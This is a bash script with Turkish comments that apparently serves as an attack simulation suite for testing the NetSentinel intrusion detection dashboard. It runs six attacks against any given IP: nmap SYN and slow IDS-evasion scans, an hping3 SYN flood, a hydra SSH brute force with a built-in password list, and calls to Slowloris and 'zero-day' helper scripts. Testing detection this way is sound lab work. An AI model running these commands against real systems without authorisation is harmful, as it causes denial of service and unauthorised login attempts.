#!/usr/bin/env bash
# ============================================================
# NetSentinel — Attack Simulation Suite
# ============================================================
# Kali Linux'tan çalıştırılacak saldırı scriptleri.
# Tüm saldırılar sırasıyla çalışır, aralarında bekleme vardır.
#
# Kullanım:
#   chmod +x simulate_attacks.sh
#   ./simulate_attacks.sh <TARGET_IP>
#
# Gereksinimler (Kali Linux'ta varsayılan olarak yüklü):
#   - nmap
#   - hping3
#   - hydra
#   - python3
# ============================================================
set -euo pipefail

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'

if [ $# -lt 1 ]; then
    echo -e "${RED}Usage: ./simulate_attacks.sh <TARGET_IP>${NC}"
    exit 1
fi

TARGET=$1
PAUSE=10  # Saldırılar arası bekleme (saniye)

echo -e "${CYAN}╔══════════════════════════════════════════════════════╗${NC}"
echo -e "${CYAN}║       NetSentinel — Attack Simulation Suite         ║${NC}"
echo -e "${CYAN}╚══════════════════════════════════════════════════════╝${NC}"
echo ""
echo -e "  Target: ${YELLOW}${TARGET}${NC}"
echo -e "  Pause:  ${PAUSE}s between attacks"
echo ""

# ── 1. Klasik Port Scan ──────────────────────────────────────
echo -e "${RED}━━━ [1/6] PORT SCAN (Nmap SYN Scan) ━━━${NC}"
echo -e "  Hedef portları keşfetme — hızlı ve gürültülü"
nmap -sS -p 1-1000 --open -T4 "$TARGET" 2>/dev/null || echo "  ⚠ Nmap failed (root gerekli olabilir)"
echo ""
echo -e "${GREEN}  ✓ Port scan completed${NC}"
echo -e "  Waiting ${PAUSE}s..."
sleep $PAUSE

# ── 2. SYN Flood DoS ─────────────────────────────────────────
echo -e "${RED}━━━ [2/6] SYN FLOOD (Hping3) ━━━${NC}"
echo -e "  TCP SYN flood — 10 saniye boyunca"
timeout 10 hping3 -S --flood -p 80 "$TARGET" 2>/dev/null &
HPING_PID=$!
sleep 10
kill $HPING_PID 2>/dev/null || true
echo ""
echo -e "${GREEN}  ✓ SYN flood completed (10s)${NC}"
echo -e "  Waiting ${PAUSE}s..."
sleep $PAUSE

# ── 3. SSH Brute Force ────────────────────────────────────────
echo -e "${RED}━━━ [3/6] SSH BRUTE FORCE (Hydra) ━━━${NC}"
echo -e "  SSH şifre deneme saldırısı — kısa wordlist"

# Kısa bir test wordlist oluştur
WORDLIST="/tmp/netsentinel_test_passwords.txt"
cat > "$WORDLIST" << 'EOF'
password
123456
admin
root
test
letmein
welcome
monkey
dragon
master
qwerty
login
password1
EOF

hydra -l admin -P "$WORDLIST" ssh://"$TARGET" -t 4 -f 2>/dev/null || echo "  ⚠ Hydra: bağlantı reddedildi veya SSH kapalı"
rm -f "$WORDLIST"
echo ""
echo -e "${GREEN}  ✓ Brute force completed${NC}"
echo -e "  Waiting ${PAUSE}s..."
sleep $PAUSE

# ── 4. Slowloris (Low-and-Slow) ──────────────────────────────
echo -e "${RED}━━━ [4/6] SLOWLORIS (Low-and-Slow DoS) ━━━${NC}"
echo -e "  Düşük hacimli, uzun süreli bağlantı saldırısı — 30 saniye"
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
python3 "$SCRIPT_DIR/attack_slowloris.py" "$TARGET" --sockets 100 --duration 30 --interval 10 2>/dev/null || echo "  ⚠ Slowloris failed"
echo ""
echo -e "${GREEN}  ✓ Slowloris completed${NC}"
echo -e "  Waiting ${PAUSE}s..."
sleep $PAUSE

# ── 5. Stealth Port Scan ─────────────────────────────────────
echo -e "${RED}━━━ [5/6] STEALTH SCAN (Nmap -T1 Sneaky) ━━━${NC}"
echo -e "  Çok yavaş port taraması — IDS atlatma denemesi"
nmap -sS -T1 -p 22,80,443,3306,8080 "$TARGET" 2>/dev/null || echo "  ⚠ Nmap failed"
echo ""
echo -e "${GREEN}  ✓ Stealth scan completed${NC}"
echo -e "  Waiting ${PAUSE}s..."
sleep $PAUSE

# ── 6. Zero-Day Simulation ───────────────────────────────────
echo -e "${RED}━━━ [6/6] ZERO-DAY SIMULATION ━━━${NC}"
echo -e "  Bilinmeyen saldırı paternleri — imza tabanlı IDS kaçırır"
python3 "$SCRIPT_DIR/attack_zero_day.py" "$TARGET" --rounds 3 --pause 2 2>/dev/null || echo "  ⚠ Zero-Day sim failed"
echo ""
echo -e "${GREEN}  ✓ Zero-Day simulation completed${NC}"

# ── Sonuç ─────────────────────────────────────────────────────
echo ""
echo -e "${CYAN}╔══════════════════════════════════════════════════════╗${NC}"
echo -e "${CYAN}║          All 6 attacks completed!                   ║${NC}"
echo -e "${CYAN}╠══════════════════════════════════════════════════════╣${NC}"
echo -e "${CYAN}║  1. Port Scan        (Nmap -sS)         Klasik     ║${NC}"
echo -e "${CYAN}║  2. SYN Flood        (Hping3)           Klasik     ║${NC}"
echo -e "${CYAN}║  3. SSH Brute Force  (Hydra)            Klasik     ║${NC}"
echo -e "${CYAN}║  4. Slowloris        (Python)           Modern     ║${NC}"
echo -e "${CYAN}║  5. Stealth Scan     (Nmap -T1)         Modern     ║${NC}"
echo -e "${CYAN}║  6. Zero-Day Sim     (Python)           Modern     ║${NC}"
echo -e "${CYAN}╚══════════════════════════════════════════════════════╝${NC}"
echo ""
echo -e "${YELLOW}Şimdi Defender makinede NetSentinel Dashboard'u kontrol et!${NC}"
